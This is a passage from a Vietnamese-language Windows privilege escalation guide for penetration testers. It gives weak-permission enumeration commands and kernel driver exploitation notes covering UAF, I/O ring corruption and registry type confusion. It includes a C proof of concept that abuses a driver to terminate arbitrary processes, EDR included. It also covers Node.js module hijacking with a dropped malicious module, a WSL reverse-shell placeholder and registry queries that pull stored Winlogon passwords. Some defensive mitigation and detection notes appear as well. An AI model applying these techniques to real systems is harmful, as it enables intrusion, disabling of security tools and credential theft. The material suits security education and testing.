[Microsoft phân biệt](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **tài khoản dịch vụ ADSync**, tài khoản chạy dịch vụ đồng bộ hóa và truy cập cơ sở dữ liệu SQL của dịch vụ, với **tài khoản kết nối AD DS**, tài khoản có quyền trong thư mục phụ thuộc vào các tính năng đồng bộ hóa đã cấu hình. Thông tin xác thực của tài khoản kết nối được lưu mã hóa trong cơ sở dữ liệu đó, còn khóa mã hóa được [bảo vệ bằng DPAPI dưới tài khoản dịch vụ ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Dịch vụ đồng bộ hóa đã cài đặt, một nhóm có tên gọi như nhóm quản trị cục bộ hoặc khả năng xem cơ sở dữ liệu—chỉ riêng những điều này không chứng minh rằng có thể giải mã thông tin xác thực hoặc leo thang đặc quyền trong miền. Hãy xem xét riêng quyền đọc thực tế đối với cơ sở dữ liệu, quyền truy cập vào tài khoản dịch vụ/khóa, bố cục cài đặt và SQL, danh tính tài khoản kết nối đã cấu hình, cũng như các đặc quyền AD hiệu lực của danh tính đó. Việc liệt kê thông thường chỉ nên hiển thị siêu dữ liệu dịch vụ và quyền truy cập, không truy vấn hoặc in các bí mật đã lưu.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Quyền trên DLL hỗ trợ trình điều khiển máy in

Trình điều khiển máy in đã cài đặt có thể lưu các DLL hỗ trợ trong `C:\ProgramData` và tải chúng vào một tiến trình in có đặc quyền cao hơn. Hãy kiểm tra ACL của thư mục trình điều khiển và các DLL cụ thể, bao gồm cả thư mục cha và điểm phân tích lại, ngay cả khi bị từ chối liệt kê máy in qua WMI. Đối với [sự cố trình điều khiển máy in Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), đường dẫn được báo cáo là `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [công bố ban đầu](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) mô tả việc tải DLL bởi `PrintIsolationHost.exe`. ACL cho phép ghi chỉ là một manh mối: hãy xác minh quyền ghi thực tế sau khi tính đến các mục từ chối, xác nhận trình điều khiển liên quan đã được cài đặt và tải tệp bằng danh tính có đặc quyền, đồng thời kiểm tra xem trình điều khiển đã cập nhật hoặc chương trình bảo mật của nhà cung cấp có khắc phục sự cố cài đặt hay chưa. Đừng kết luận có lỗ hổng chỉ dựa vào tên thư mục hoặc phiên bản trình điều khiển.

### <span class="translation-source-anchor" id="write-permissions"></span>Quyền ghi

Kiểm tra xem bạn có thể sửa đổi một tệp cấu hình nào đó để đọc một tệp đặc biệt, hoặc sửa đổi một tệp nhị phân sẽ được tài khoản Quản trị viên thực thi hay không (schedtasks).

Có thể tìm các quyền thư mục/tệp yếu trong hệ thống bằng cách thực hiện:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Duy trì truy cập/thực thi bằng cơ chế tự động tải plugin của Notepad++

Notepad++ tự động tải mọi DLL plugin nằm trong các thư mục con `plugins`. Nếu có bản cài đặt di động/bản sao cho phép ghi, việc thả một plugin độc hại vào đó sẽ tự động thực thi mã bên trong `notepad++.exe` mỗi lần khởi chạy (bao gồm cả từ `DllMain` và các callback của plugin).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Chạy khi khởi động

**Kiểm tra xem bạn có thể ghi đè mục đăng ký hoặc tệp nhị phân nào đó sẽ được một người dùng khác thực thi hay không.**\
**Đọc** **trang sau** để tìm hiểu thêm về các **vị trí autorun đáng chú ý có thể dùng để leo thang đặc quyền**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Trình điều khiển

Đối với các primitive gây hỏng bộ nhớ trong trình điều khiển và cách sử dụng sau khi khai thác primitive, hãy bắt đầu với [chỉ mục nghiên cứu kernel Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Các cuộc đua trong thao tác tệp và lỗi kiểm tra quyền truy cập vẫn được liên kết bên dưới.

Tìm các trình điều khiển **bên thứ ba đáng ngờ/có lỗ hổng**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Nếu trình điều khiển cung cấp primitive đọc/ghi kernel tùy ý (thường gặp trong các trình xử lý IOCTL được thiết kế kém), bạn có thể leo thang đặc quyền bằng cách đánh cắp trực tiếp token SYSTEM từ bộ nhớ kernel.<sup>[[13]](#references)</sup> Xem kỹ thuật từng bước tại đây:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Tài liệu liên quan về khai thác kernel Windows:

Đối với trường hợp ring buffer ở chế độ kernel có các thanh ghi đọc/ghi được phép ghi từ user mode, hãy xem [biến thể truyền luồng lặp USB MIDI](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Đối với lỗi điều kiện tranh chấp mà lời gọi dễ bị tấn công mở một đường dẫn Object Manager do kẻ tấn công kiểm soát, việc cố ý làm chậm quá trình tra cứu (bằng cách dùng các thành phần có độ dài tối đa hoặc chuỗi thư mục sâu) có thể kéo dài khoảng thời gian từ vài micro giây lên hàng chục micro giây:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Lỗi UAF trong hàng đợi có thể hủy an toàn, rò rỉ paged pool và các bước chuyển hướng qua I/O ring

Một số chuỗi LPE trong kernel Windows có thể được xây dựng từ hai lỗi riêng lẻ vốn yếu: một **điều kiện tranh chấp vòng đời trong hàng đợi có thể hủy an toàn** khiến một yêu cầu/CBD bị giải phóng trong khi khóa hàng đợi vẫn đang được giữ, và một lỗi rò rỉ **nhả khóa trước khi sao chép** làm lộ một vùng cấp phát paged pool đã được giải phóng trong `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Ghi chú kiểm tra và khai thác:

- **Giải phóng khi đang giữ khóa + hủy sau đó**: tìm đường xử lý thành công có trình tự **Acquire -> CompleteRequest/free -> Release** , trong khi đường hủy có trình tự **Acquire -> RemoveIo(con trỏ cũ) -> Release -> CompleteCanceledIo**. Nếu đường xử lý thành công đi đến `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` trước khi nhả khóa CBDQ/CSQ, một luồng bị chặn ở `NtCancelIoFileEx -> IopCsqCancelRoutine` có thể tiếp tục chạy sau đó và truyền một `PFLT_CALLBACK_DATA` đã được giải phóng trở lại callback xóa của trình điều khiển.
- **Chiếm lại đối tượng hàng đợi đã được giải phóng** bằng một vùng cấp phát paged pool cùng kích thước do kẻ tấn công kiểm soát. Các Data Queue Entry của `NPFS` hữu ích vì có thể kiểm soát payload và kích thước, rồi thăm dò chúng sau đó bằng các thao tác đọc/xem trước trên pipe. Nếu đối tượng đã giải phóng chứa các liên kết danh sách, hãy ghi đè chúng bằng một **danh sách vòng gồm các nút yêu cầu giả trong bộ nhớ user** để trình điều khiển liên tục xử lý các cấu trúc yêu cầu do kẻ tấn công định nghĩa thay vì dừng tại đầu danh sách ban đầu.
- **Nâng cấp một thao tác ghi có thể dự đoán**: nếu yêu cầu giả chuyển hướng một con trỏ ngữ cảnh lồng nhau được dùng cho các thao tác ghi phục vụ quản lý (dấu thời gian / QPC / các trường liền kề refcount), bạn có thể đạt được thao tác ghi kernel **kiểm soát được địa chỉ nhưng không kiểm soát được giá trị** . Trong trường hợp đó, hãy nhắm vào trường **length/size** của một đối tượng pool được phun thay vì con trỏ mã/dữ liệu cuối cùng, rồi duyệt qua vùng phun cho đến khi đối tượng bị hỏng tạo ra một lần **đọc pool phân trang vượt giới hạn**.
- **Mẫu tiết lộ có thể khai thác race**: bất kỳ syscall nào thực hiện `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` đều là ứng viên sáng giá. Độ tin cậy tăng lên khi kẻ tấn công có thể mở rộng bộ đệm được sao chép (ví dụ: thêm nhiều mục danh sách/tài nguyên làm tăng kích thước cấp phát cuối cùng của bộ tuần tự hóa), vì quá trình sao chép dài hơn sẽ mở rộng cửa sổ thay thế mà không nhất thiết làm máy bị treo.
- **Các đích nạp lại giàu con trỏ**: các mảng bộ đệm đã đăng ký của **I/O ring** trên Windows là đích tiết lộ tuyệt vời vì kích thước pool phân trang của chúng do kẻ tấn công kiểm soát (`8 * regBufferCnt`) và mỗi phần tử là một con trỏ kernel tới `_IOP_MC_BUFFER_ENTRY`. Rò rỉ một trong các mảng này, khôi phục `IORING_OBJECT` xung quanh, rồi làm hỏng **`RegBuffers`** và **`RegBuffersCount`** để các thao tác I/O ring tiếp theo sử dụng các mục giả mạo do kẻ tấn công tạo ra và cho phép đọc/ghi kernel tùy ý. Nếu thao tác ghi duy nhất hiện có cho bạn một byte ổn định (ví dụ từ `KUSER_SHARED_DATA+0x14`), hãy dùng **các lần ghi không căn chỉnh chồng lấp** để tạo một con trỏ người dùng gồm các byte lặp lại như `0x0101010101010101`, ánh xạ nó bằng `VirtualAlloc`, và đặt mảng bộ đệm đã đăng ký giả mạo vào đó.<sup>[[30]](#references)</sup>

Các dấu hiệu hữu ích để gỡ lỗi:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Sau khi có được khả năng đọc/ghi kernel tùy ý từ I/O ring bị làm hỏng, hãy đánh cắp token SYSTEM theo quy trình hậu khai thác tiêu chuẩn:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Các primitive làm hỏng bộ nhớ hive Registry

Các lỗ hổng hive hiện đại cho phép bố trí bộ nhớ có tính xác định, khai thác các hậu duệ HKLM/HKU có thể ghi và biến việc làm hỏng siêu dữ liệu thành tràn pool phân trang của kernel mà không cần trình điều khiển tùy chỉnh. Tìm hiểu toàn bộ chuỗi tại đây:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Nhầm lẫn kiểu ở chế độ trực tiếp của `RtlQueryRegistryValues` từ các đường dẫn do kẻ tấn công kiểm soát

Một số trình điều khiển chấp nhận đường dẫn Registry từ userland, chỉ xác thực rằng đó là chuỗi UTF-16 hợp lệ, rồi gọi `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` với `RTL_QUERY_REGISTRY_DIRECT` vào một biến scalar trên ngăn xếp như `int readValue`. Nếu thiếu `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` sẽ được diễn giải theo kiểu Registry **thực tế** , chứ không phải kiểu mà nhà phát triển mong đợi.

Điều này tạo ra hai primitive hữu ích:<sup>[[24]](#references)[[25]](#references)</sup>

- **Deputy bị nhầm lẫn / oracle**: đường dẫn tuyệt đối `\Registry\...` do người dùng kiểm soát cho phép trình điều khiển truy vấn các khóa do kẻ tấn công chọn, làm lộ sự tồn tại thông qua mã trả về/nhật ký và đôi khi đọc được các giá trị mà bên gọi không thể truy cập trực tiếp.
- **Làm hỏng bộ nhớ kernel**: đích scalar như `&readValue` bị nhầm kiểu thành `REG_QWORD`, `UNICODE_STRING` hoặc bộ đệm nhị phân có kích thước tùy theo kiểu giá trị Registry.

Ghi chú khai thác thực tế:

- **Biện pháp giảm thiểu từ Windows 8 trở lên**: nếu truy vấn chạm tới một **hive không đáng tin cậy** bằng `RTL_QUERY_REGISTRY_DIRECT` nhưng không có `RTL_QUERY_REGISTRY_TYPECHECK`, các bên gọi từ kernel sẽ gặp sự cố với `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Để duy trì khả năng khai thác, hãy tìm **các khóa bên trong hive hệ thống đáng tin cậy mà kẻ tấn công có thể ghi** thay vì đưa giá trị vào `HKCU`.
- **Đưa dữ liệu vào hive đáng tin cậy**: dùng NtObjectManager để liệt kê các khóa hậu duệ có thể ghi của `\Registry\Machine`, rồi chạy lại quá trình quét bằng token **độ toàn vẹn thấp** được sao chép để tìm các khóa có thể truy cập từ ngữ cảnh sandbox:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: thao tác ghi trực tiếp 8 byte vào `int` 4 byte sẽ làm hỏng dữ liệu ngăn xếp liền kề và có thể ghi đè một phần con trỏ hàm/callback gần đó.
- **`REG_SZ` / `REG_EXPAND_SZ`**: chế độ trực tiếp yêu cầu `EntryContext` trỏ tới một `UNICODE_STRING`. Nếu mã trước tiên nạp một `REG_DWORD` do kẻ tấn công kiểm soát vào biến scalar trên ngăn xếp rồi dùng lại chính bộ đệm đó để đọc chuỗi, kẻ tấn công sẽ kiểm soát `Length`/`MaximumLength` và ảnh hưởng một phần đến con trỏ `Buffer`, từ đó tạo ra một thao tác ghi kernel được kiểm soát một phần.
- **`REG_BINARY`**: đối với dữ liệu nhị phân lớn, chế độ trực tiếp xem `LONG` đầu tiên tại `EntryContext` là kích thước bộ đệm có dấu. Nếu lần đọc `REG_DWORD` trước đó để lại một giá trị do kẻ tấn công kiểm soát **âm** trong biến vô hướng được dùng lại, truy vấn `REG_BINARY` tiếp theo sẽ sao chép trực tiếp byte do kẻ tấn công kiểm soát đè lên các vị trí ngăn xếp liền kề; đây thường là cách gọn nhất để ghi đè hoàn toàn con trỏ callback.

Mẫu săn tìm hiệu quả: **đọc các kiểu dữ liệu registry không đồng nhất vào cùng một biến trên ngăn xếp mà không khởi tạo lại biến**. Tìm bằng grep `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, các con trỏ `EntryContext` được dùng lại và các đường dẫn mã trong đó lần đọc registry đầu tiên quyết định việc có thực hiện lần đọc thứ hai hay không.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Lạm dụng việc thiếu FILE_DEVICE_SECURE_OPEN trên các đối tượng thiết bị (LPE + vô hiệu hóa EDR)

Một số trình điều khiển bên thứ ba có chữ ký tạo đối tượng thiết bị bằng SDDL chặt chẽ thông qua IoCreateDeviceSecure nhưng quên đặt FILE_DEVICE_SECURE_OPEN trong DeviceCharacteristics. Nếu không có cờ này, DACL bảo mật sẽ không được thực thi khi mở thiết bị qua đường dẫn có thêm thành phần, cho phép bất kỳ người dùng không có đặc quyền nào lấy được handle bằng cách sử dụng đường dẫn không gian tên như sau:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\abất cứ điều gì
- \\ .\\amsdk\\anyfile (từ một trường hợp thực tế)

Khi người dùng có thể mở thiết bị, họ có thể lạm dụng các IOCTL đặc quyền mà trình điều khiển cung cấp để nâng quyền và can thiệp. Các khả năng ghi nhận được ngoài thực tế gồm:
- Trả về handle có toàn quyền truy cập vào các tiến trình bất kỳ (đánh cắp token / mở shell SYSTEM qua DuplicateTokenEx/CreateProcessAsUser).
- Đọc/ghi đĩa thô không hạn chế (can thiệp khi ngoại tuyến, thủ thuật duy trì hiện diện lúc khởi động).
- Chấm dứt các tiến trình bất kỳ, bao gồm Protected Process/Light (PP/PPL), cho phép vô hiệu hóa AV/EDR từ vùng người dùng thông qua kernel.

Mẫu PoC tối giản (chế độ người dùng):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Biện pháp giảm thiểu dành cho nhà phát triển
- Luôn đặt FILE_DEVICE_SECURE_OPEN khi tạo đối tượng thiết bị dự kiến được giới hạn quyền truy cập bằng DACL.
- Xác thực ngữ cảnh của bên gọi đối với các thao tác đặc quyền. Thêm bước kiểm tra PP/PPL trước khi cho phép chấm dứt tiến trình hoặc trả về handle.
- Giới hạn IOCTL (mặt nạ quyền truy cập, METHOD_*, xác thực đầu vào) và cân nhắc dùng mô hình trung gian thay vì cấp trực tiếp đặc quyền kernel.

Ý tưởng phát hiện dành cho người phòng thủ
- Giám sát các lần mở từ chế độ người dùng đối với tên thiết bị đáng ngờ (ví dụ: \\ .\\amsdk*) và các chuỗi IOCTL cụ thể có dấu hiệu bị lạm dụng.
- Áp dụng danh sách chặn trình điều khiển dễ bị tổn thương của Microsoft (HVCI/WDAC/Smart App Control) và duy trì danh sách cho phép/từ chối của riêng bạn.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Chiếm quyền DLL qua PATH

Nếu bạn có **quyền ghi trong một thư mục nằm trong PATH** , bạn có thể chiếm quyền một DLL được tiến trình tải và **nâng quyền**.<sup>[[2]](#references)</sup>

Kiểm tra quyền của tất cả thư mục trong PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Để biết thêm thông tin về cách lạm dụng kết quả kiểm tra này:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Chiếm quyền phân giải mô-đun Node.js / Electron thông qua `C:\node_modules`

Đây là biến thể **đường dẫn tìm kiếm không được kiểm soát trên Windows** , ảnh hưởng đến các ứng dụng **Node.js** và **Electron** khi chúng thực hiện một lệnh nhập trần như `require("foo")` và mô-đun dự kiến **bị thiếu**.<sup>[[20]](#references)</sup>

Node phân giải các gói bằng cách đi ngược lên cây thư mục và kiểm tra các thư mục `node_modules` ở từng thư mục cha. Trên Windows, quá trình này có thể đi tới thư mục gốc của ổ đĩa, vì vậy ứng dụng được khởi chạy từ `C:\Users\Administrator\project\app.js` có thể sẽ dò tìm tại:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Nếu **người dùng có ít đặc quyền** có thể tạo `C:\node_modules`, họ có thể đặt một tệp `foo.js` độc hại (hoặc thư mục gói) rồi chờ một **tiến trình Node/Electron có đặc quyền cao hơn** phân giải phần phụ thuộc bị thiếu. Mã độc thực thi trong ngữ cảnh bảo mật của tiến trình nạn nhân, do đó đây trở thành **LPE** bất cứ khi nào mục tiêu chạy với quyền quản trị viên, từ một tác vụ theo lịch/dịch vụ được nâng quyền hoặc từ một ứng dụng máy tính để bàn có đặc quyền tự khởi động.

Điều này đặc biệt phổ biến khi:

- một phần phụ thuộc được khai báo trong `optionalDependencies`<sup>[[22]](#references)</sup>
- một thư viện bên thứ ba bọc `require("foo")` trong `try/catch` và tiếp tục khi xảy ra lỗi
- một gói bị xóa khỏi bản dựng dùng cho môi trường production, bị bỏ sót khi đóng gói hoặc cài đặt không thành công
- lệnh `require()` dễ bị tấn công nằm sâu trong cây phụ thuộc thay vì trong mã ứng dụng chính

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Tìm kiếm mục tiêu dễ bị tấn công

Dùng **Procmon** để xác minh đường dẫn phân giải:<sup>[[23]](#references)</sup>

- Lọc theo `Process Name` = tệp thực thi mục tiêu (`node.exe`, tệp EXE của ứng dụng Electron hoặc tiến trình bao bọc)
- Lọc theo `Path` `contains` `node_modules`
- Tập trung vào `NAME NOT FOUND` và lần mở thành công cuối cùng trong `C:\node_modules`

Các mẫu hữu ích khi rà soát mã trong tệp `.asar` đã giải nén hoặc mã nguồn ứng dụng:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Khai thác

1. Xác định **tên gói bị thiếu** từ Procmon hoặc qua rà soát mã nguồn.
2. Tạo thư mục tra cứu gốc nếu thư mục đó chưa tồn tại:

```powershell
mkdir C:\node_modules
```

3. Thả mô-đun có đúng tên dự kiến:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Kích hoạt ứng dụng nạn nhân. Nếu ứng dụng thử gọi `require("foo")` và mô-đun hợp lệ không tồn tại, Node có thể tải `C:\node_modules\foo.js`.

Các ví dụ thực tế về mô-đun tùy chọn bị thiếu phù hợp với kiểu này gồm `bluebird` và `utf-8-validate`, nhưng **kỹ thuật** mới là phần có thể tái sử dụng: tìm bất kỳ **lệnh nhập trần bị thiếu** nào mà một tiến trình Node/Electron có đặc quyền trên Windows sẽ phân giải.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ý tưởng phát hiện và tăng cường bảo mật

- Cảnh báo khi người dùng tạo `C:\node_modules` hoặc ghi tệp/gói `.js` mới vào đó.
- Tìm các tiến trình có tính toàn vẹn cao đang đọc từ `C:\node_modules\*`.
- Đóng gói tất cả phần phụ thuộc lúc chạy trong môi trường sản xuất và kiểm tra việc sử dụng `optionalDependencies`.
- Rà soát mã bên thứ ba để tìm các mẫu `try { require("...") } catch {}` âm thầm.
- Tắt các bước kiểm tra tùy chọn nếu thư viện hỗ trợ (ví dụ: một số cấu hình triển khai `ws` có thể tránh bước kiểm tra `utf-8-validate` cũ bằng `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Mạng

### <span class="translation-source-anchor" id="shares"></span>Chia sẻ

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>tệp hosts

Kiểm tra xem tệp hosts có mã cứng các máy tính đã biết khác hay không

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Giao diện mạng & DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Cổng đang mở

Kiểm tra các **dịch vụ bị hạn chế** từ bên ngoài

```bash
netstat -ano #Opened ports?
```

Đối với trình lắng nghe cục bộ, hãy đối chiếu PID của nó với chủ sở hữu tiến trình, đường dẫn tệp thực thi và mọi dịch vụ hoặc tác vụ đã lên lịch khởi chạy nó. Dịch vụ điều khiển từ xa chỉ có thể cấp quyền truy cập dưới danh nghĩa người dùng máy tính để bàn của dịch vụ nếu cơ chế xác thực và các biện pháp kiểm soát lệnh cho phép. Ứng dụng TCP tùy chỉnh chạy dưới tài khoản có đặc quyền cao hơn là một mục tiêu cần rà soát riêng: trình lắng nghe và đường dẫn tệp nhị phân chỉ là manh mối thụ động, trong khi một lỗ hổng làm hỏng bộ nhớ có thể khai thác sau khi xác thực đòi hỏi phải phân tích chính tệp nhị phân đó cùng dữ liệu đầu vào mà nó có thể tiếp nhận. Nếu một cổng bị lộ có vẻ thuộc về tiến trình hệ thống, hãy đối chiếu với [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) trước khi xác định dịch vụ phụ trợ; chỉ riêng quy tắc chuyển tiếp không chứng minh được đích có thể truy cập hoặc dễ bị tấn công.

### <span class="translation-source-anchor" id="routing-table"></span>Bảng định tuyến

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Bảng ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Quy tắc tường lửa

[**Kiểm tra trang này để xem các lệnh liên quan đến Tường lửa**](../basic-cmd-for-pentesters.md#firewall) **(liệt kê quy tắc, tạo quy tắc, tắt, tắt...)**

Thêm[ lệnh liệt kê thông tin mạng tại đây](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Hệ thống con Windows dành cho Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Tệp nhị phân `bash.exe` cũng có thể được tìm thấy tại `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Nếu có được quyền người dùng root, bạn có thể lắng nghe trên bất kỳ cổng nào (lần đầu dùng `nc.exe` để lắng nghe trên một cổng, giao diện đồ họa sẽ hỏi bạn có cho phép `nc` qua tường lửa hay không).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Để dễ dàng khởi chạy bash với quyền root, bạn có thể thử `--default-user root`

Bạn có thể khám phá hệ thống tệp `WSL` trong thư mục `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Quyền `root` trên Linux trong WSL tự nó không cấp quyền Quản trị viên Windows. Nếu danh tính Windows hiện tại có thể đọc hệ thống tệp của một bản phân phối, hãy kiểm tra các tệp lịch sử shell (bao gồm `/root/.bash_history`) để tìm các lệnh có thể đã ghi lại thông tin xác thực; việc nâng quyền vẫn cần một tài khoản có đặc quyền cao hơn hợp lệ và một phương thức xác thực được cho phép. Cấu trúc `LocalState\rootfs` áp dụng cho các bản cài đặt WSL cũ; WSL 2 thường lưu trữ bản phân phối trong một [đĩa ảo `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), vì vậy trước tiên hãy xác định bản phân phối và đường dẫn lưu trữ thực tế. Tránh in nội dung lịch sử trong quá trình liệt kê tự động.

## <span class="translation-source-anchor" id="windows-credentials"></span>Thông tin xác thực Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Thông tin xác thực Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

